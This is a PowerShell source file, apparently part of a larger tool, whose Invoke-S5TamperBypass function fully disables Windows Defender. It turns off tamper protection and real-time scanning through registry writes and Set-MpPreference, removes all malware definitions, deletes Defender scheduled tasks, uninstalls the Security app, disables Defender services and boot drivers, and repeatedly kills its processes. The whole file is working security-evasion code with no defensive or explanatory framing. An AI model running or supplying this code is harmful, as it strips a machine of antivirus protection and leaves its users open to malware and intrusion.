function Set-S5RegForce {
    param([string]$Path, [string]$Name, [object]$Value, [string]$Type = 'DWord')
    if (-not (Test-Path $Path)) {
        try { New-Item -Path $Path -Force | Out-Null } catch { return }
    }
    try {
        if (Get-Command Set-S5Reg -ErrorAction SilentlyContinue) {
            Set-S5Reg -Path $Path -Name $Name -Value $Value -Backup -ErrorAction SilentlyContinue | Out-Null
        } else {
            Set-ItemProperty -Path $Path -Name $Name -Value $Value -Type $Type -Force -ErrorAction Stop
        }
    } catch {
        $regPath = $Path -replace '^HKLM:\\', 'HKLM\' -replace '^HKCU:\\', 'HKCU\'
        $v = if ($Value -is [string]) { "`"$Value`"" } else { $Value }
        reg.exe add $regPath /v $Name /t REG_DWORD /d $v /f 2>$null | Out-Null
    }
}

function Invoke-S5TamperBypass {
    Write-S5Log '=== TAMPER BYPASS (no Defender app needed) ===' 'WARN'

    $regPairs = @(
        @{ P = 'HKLM:\SOFTWARE\Microsoft\Windows Defender\Features'; N = 'TamperProtection'; V = 0 },
        @{ P = 'HKLM:\SOFTWARE\Microsoft\Windows Defender\Features'; N = 'TamperProtectionSource'; V = 2 },
        @{ P = 'HKLM:\SOFTWARE\Policies\Microsoft\Windows Defender\Features'; N = 'TamperProtection'; V = 0 },
        @{ P = 'HKLM:\SOFTWARE\Policies\Microsoft\Windows Defender'; N = 'DisableAntiSpyware'; V = 1 },
        @{ P = 'HKLM:\SOFTWARE\Policies\Microsoft\Windows Defender'; N = 'DisableAntiVirus'; V = 1 },
        @{ P = 'HKLM:\SOFTWARE\Microsoft\Windows Defender'; N = 'DisableAntiSpyware'; V = 1 },
        @{ P = 'HKLM:\SOFTWARE\Microsoft\Windows Defender'; N = 'DisableRoutinelyTakingAction'; V = 1 },
        @{ P = 'HKLM:\SOFTWARE\Microsoft\Windows Defender\UX Configuration'; N = 'SuppressRebootNotification'; V = 1 },
        @{ P = 'HKLM:\SOFTWARE\Microsoft\Windows Defender\UX Configuration'; N = 'Notification_Suppress'; V = 1 },
        @{ P = 'HKLM:\SOFTWARE\Policies\Microsoft\Windows Defender\Real-Time Protection'; N = 'DisableRealtimeMonitoring'; V = 1 },
        @{ P = 'HKLM:\SOFTWARE\Policies\Microsoft\Windows Defender\Real-Time Protection'; N = 'DisableBehaviorMonitoring'; V = 1 },
        @{ P = 'HKLM:\SOFTWARE\Policies\Microsoft\Windows Defender\Real-Time Protection'; N = 'DisableOnAccessProtection'; V = 1 },
        @{ P = 'HKLM:\SOFTWARE\Policies\Microsoft\Windows Defender\Real-Time Protection'; N = 'DisableIOAVProtection'; V = 1 },
        @{ P = 'HKLM:\SOFTWARE\Policies\Microsoft\Windows Defender\Real-Time Protection'; N = 'DisableScriptScanning'; V = 1 }
    )
    foreach ($r in $regPairs) { Set-S5RegForce -Path $r.P -Name $r.N -Value $r.V }

    if (Get-Command Set-MpPreference -ErrorAction SilentlyContinue) {
        try {
            Set-MpPreference -DisableTamperProtection $true -DisableRealtimeMonitoring $true `
                -DisableBehaviorMonitoring $true -DisableIOAVProtection $true `
                -DisableScriptScanning $true -DisableArchiveScanning $true `
                -DisableIntrusionPreventionSystem $true -ErrorAction Stop
            Write-S5Log 'Set-MpPreference: TamperProtection disabled via cmdlet' 'OK'
        } catch {
            Write-S5Log "Set-MpPreference tamper skip: $_ (registry still applied)" 'WARN'
        }
    }

    $mp = "${env:ProgramFiles}\Windows Defender\MpCmdRun.exe"
    if (Test-Path $mp) {
        Start-Process -FilePath $mp -ArgumentList '-RemoveDefinitions', '-All' -Wait -NoNewWindow -ErrorAction SilentlyContinue
        Write-S5Log 'MpCmdRun -RemoveDefinitions -All executed' 'OK'
    }

    Get-ScheduledTask -ErrorAction SilentlyContinue | Where-Object {
        $_.TaskPath -match 'Windows Defender|Windows Defender\\|\\Microsoft\\Windows\\Windows Defender'
    } | ForEach-Object {
        try {
            Disable-ScheduledTask -TaskName $_.TaskName -TaskPath $_.TaskPath -ErrorAction SilentlyContinue | Out-Null
            Unregister-ScheduledTask -TaskName $_.TaskName -TaskPath $_.TaskPath -Confirm:$false -ErrorAction SilentlyContinue | Out-Null
        } catch { }
    }

    foreach ($pkg in Get-AppxPackage -AllUsers -ErrorAction SilentlyContinue | Where-Object {
        $_.Name -match 'SecHealthUI|WindowsSecHealthUI|Microsoft.Windows.SecHealthUI'
    }) {
        try {
            Remove-AppxPackage -Package $pkg.PackageFullName -AllUsers -ErrorAction SilentlyContinue
            Write-S5Log "Removed Security app: $($pkg.Name)" 'OK'
        } catch { }
    }

    foreach ($ctrl in @('CurrentControlSet', 'ControlSet001')) {
        foreach ($svc in @('WinDefend', 'WdNisSvc', 'WdNisSrv', 'Sense', 'MDCoreSvc', 'SecurityHealthService', 'wscsvc', 'WdFilter', 'WdBoot')) {
            $p = "HKLM:\SYSTEM\$ctrl\Services\$svc"
            if (Test-Path $p) {
                Set-ItemProperty -Path $p -Name 'Start' -Value 4 -Type DWord -Force -ErrorAction SilentlyContinue
            }
            sc.exe config $svc start= disabled 2>$null | Out-Null
            sc.exe stop $svc 2>$null | Out-Null
        }
    }

    for ($i = 0; $i -lt 8; $i++) {
        foreach ($n in @('MsMpEng', 'NisSrv', 'SecurityHealthService', 'SecurityHealthSystray', 'smartscreen', 'MpCmdRun')) {
            Get-Process -Name $n -ErrorAction SilentlyContinue | Stop-Process -Force -ErrorAction SilentlyContinue
        }
        Start-Sleep -Milliseconds 300
    }

    Write-S5Log 'Tamper bypass done — Defender UI not required. Reboot once.' 'OK'
}
